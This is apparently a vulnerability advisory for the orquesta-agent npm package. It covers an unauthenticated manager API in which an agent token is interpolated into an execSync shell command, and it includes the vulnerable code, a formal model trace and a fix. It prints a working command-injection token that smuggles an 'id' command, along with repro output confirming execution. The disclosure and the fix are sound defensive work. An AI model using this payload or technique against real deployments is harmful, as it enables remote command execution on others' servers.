# orquesta-agent 0.2.318 executes unauthenticated shell commands through a manager agent token

`orquesta-agent@0.2.318` ships a manager UI with no authentication. Its host guard accepts any IP-literal `Host` header, so when an operator exposes the manager with the supported `--host 0.0.0.0` flag, remote requests pass without credentials. `POST /api/agents` stores an attacker-supplied agent token, and `GET /api/agents` interpolates the token into an `execSync("ps aux | grep \"...\"")` shell command. A crafted token breaks out of the quotes and runs commands as the server OS user.

## The bug

The `orquesta-agent ui` command defaults to `--host localhost` but exposes `--host` as a supported option (`dist/index.js:2139-2153`); the repro starts it with `--host 0.0.0.0`. `startServer` installs only the `localOnly(options.host)` middleware before the API routes (`dist/ui/server.js:19`), and no authentication or session check exists.

`hostAllowed` accepts any IP literal and loopback name (`dist/ui/local-guard.js:10-20`):

```js
export function hostAllowed(hostHeader, boundHost) {
    if (!hostHeader) return false;
    const name = hostnameOf(hostHeader);
    if (LOOPBACK_NAMES.has(name) || name.endsWith('.localhost')) return true;
    if (isIP(name)) return true;
    const bound = hostnameOf(boundHost);
    return bound !== '' && bound !== '0.0.0.0' && bound !== '::' && name === bound;
}
```

`checkLocalRequest` only rejects a forbidden `Host`; requests without `Origin` or `Sec-Fetch-Site` are accepted (`dist/ui/local-guard.js:21-45`). A remote `curl` to `http://172.31.2.11:33230/api/system` carries `Host: 172.31.2.11:33230`, which passes `isIP()`; the repro's negative control with `Host: evil.example` returns `403`.

`POST /api/agents` accepts `name`, `workingDir`, and `token` with only an empty-value check (`dist/ui/server.js:245-263`). `createAgent` stores the token verbatim (`dist/ui/manager.js:357-368`). When an agent has no PID file, `getAgentStatus` calls `detectRunningAgent` (`dist/ui/manager.js:173-174`), and `getAllAgentsInfo` calls `getAgentStatus` for every saved agent (`dist/ui/manager.js:290-300`); `GET /api/agents` invokes `getAllAgentsInfo()` (`dist/ui/server.js:174-177`). `detectRunningAgent` slices the token to 20 characters and interpolates it into `execSync` inside double quotes (`dist/ui/manager.js:99-103`):

```js
const tokenFragment = agent.token.slice(0, 20);
const psOutput = execSync(`ps aux | grep "${tokenFragment}" | grep -v grep || true`, { encoding: 'utf-8' });
```

The repro uses the 18-character token `x";id>/tmp/q7987;#`, which fits entirely in the first 20 characters. The shell command becomes `ps aux | grep "x";id>/tmp/q7987;#" | grep -v grep || true`, running `id` and writing its output to the marker. The fresh-install reproduction over non-loopback `172.31.2.11:33230` shows the guard acceptance, the injected token, and the marker:

```console
$ ORQUESTA_PACKAGE_DIR=…/node_modules/orquesta-agent node audit/repro/orquesta-agent-token-shell-injection.mjs
listener=172.31.2.11:33230
systemStatus=200 body={"version":"0.2.318","platform":"linux","nodeVersion":"v26.13.1","cwd":"/tmp/orquesta-agent-repro-ZY2VVB","hasOrquestaCli":true,"hasClaudeCli":true,"claudeAuth":{"authenticated":true,"method":"web_subscription"},"sandbox":{"available":false,"version":null}}
blockedHostStatus=403 body={"error":"forbidden","reason":"host not allowed"}
createStatus=201 token=x";id>/tmp/q7987;#
createBody={"name":"pwn","workingDir":"/tmp/orquesta-agent-repro-ZY2VVB","token":"x\";id>/tmp/q7987;#","cliPreference":"auto","permissionMode":"auto","sandbox":false,"sandboxMode":"standard","sandboxExtraPaths":[],"autoStart":false,"autoPull":true,"id":"agent-1797619687233-mbo252922","createdAt":"2026-12-18T18:48:07.233Z","updatedAt":"2026-12-18T18:48:07.233Z"}
listStatus=200
listBody=[{"name":"pwn","workingDir":"/tmp/orquesta-agent-repro-ZY2VVB","token":"x\";id>/tmp/q7987;#","cliPreference":"auto","permissionMode":"auto","sandbox":false,"sandboxMode":"standard","sandboxExtraPaths":[],"autoStart":false,"autoPull":true,"id":"agent-1797619687233-mbo252922","createdAt":"2026-12-18T18:48:07.233Z","updatedAt":"2026-12-18T18:48:07.233Z","status":"running","pid":557985,"lastSeen":"Detected (started outside UI)"}]
marker=uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),24(cdrom),27(sudo),30(dip),105(lxd),987(docker)
```

No credentials were sent. The first `GET /api/agents` creates the agent status, sees no PID file, and executes the injected shell command; the marker contains the service user's `id` output. `GET /api/export`, `GET /api/agents/:id`, and update routes reach the same sink, and `GET /api/agents` also returns saved agent tokens in its JSON response.

`orquesta-agent@0.2.318` is the latest npm release as of 2026-12-18 (published `2026-12-18T17:45:16Z`). OSV returned `{}` for version `0.2.318`; the package repository URL `https://github.com/orquesta/orquesta-agent` returned 404, so no upstream fix or advisory was available. The default `--host localhost` listener is not remotely reachable; the finding applies when an operator binds the manager to `0.0.0.0` or another non-loopback address for a VM, container, or LAN deployment. CVSS 3.1 is **9.8** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) for that non-loopback deployment; it is not 10.0 because the command executes inside the manager Node process as its OS user.

## The model

Exposing the manager must not let an unauthenticated token reach a shell. The invariant: a shell command requires authentication.

```ts
let managerExposed = false;
let requestSent = false;
let requestAuthenticated = false;
let agentCreated = false;
let shellRan = false;

export function exposeManager(): void {
  if (managerExposed) return;
  managerExposed = true;
}

export function createAgent(): void {
  if (!managerExposed || agentCreated) return;
  requestSent = true;
  agentCreated = true;
}

export function listAgents(): void {
  if (!agentCreated || shellRan) return;
  shellRan = true;
}

export function shellRequiresAuthentication(): boolean {
  return !shellRan || requestAuthenticated;
}
```

## What TLA-ts found

```text
Error: Invariant shellRequiresAuthentication is violated.

State 1: <Initial predicate>
/\ managerExposed = FALSE
/\ requestSent = FALSE
/\ requestAuthenticated = FALSE
/\ agentCreated = FALSE
/\ shellRan = FALSE

State 2: <exposeManager()>
/\ managerExposed = TRUE
/\ requestSent = FALSE
/\ requestAuthenticated = FALSE
/\ agentCreated = FALSE
/\ shellRan = FALSE

State 3: <createAgent()>
/\ managerExposed = TRUE
/\ requestSent = TRUE
/\ requestAuthenticated = FALSE
/\ agentCreated = TRUE
/\ shellRan = FALSE

State 4: <listAgents()>
/\ managerExposed = TRUE
/\ requestSent = TRUE
/\ requestAuthenticated = FALSE
/\ agentCreated = TRUE
/\ shellRan = TRUE
```

## The fix

Avoid the shell for process matching and restrict stored tokens to a safe character set:

```diff
--- a/dist/ui/manager.js
+++ b/dist/ui/manager.js
@@ -101,3 +101,3 @@
         // Use ps to find processes with matching token (more reliable than process name)
         const tokenFragment = agent.token.slice(0, 20); // Use first 20 chars for matching
-        const psOutput = execSync(`ps aux | grep "${tokenFragment}" | grep -v grep || true`, { encoding: 'utf-8' });
+        const psOutput = execSync('ps aux', { encoding: 'utf-8' }).split('\n').filter(line => line.includes(tokenFragment) && !line.includes('grep')).join('\n');
```

The manager should also validate the token against a safe pattern on `POST /api/agents` and require authentication (or keep the default loopback bind while serving only local requests).
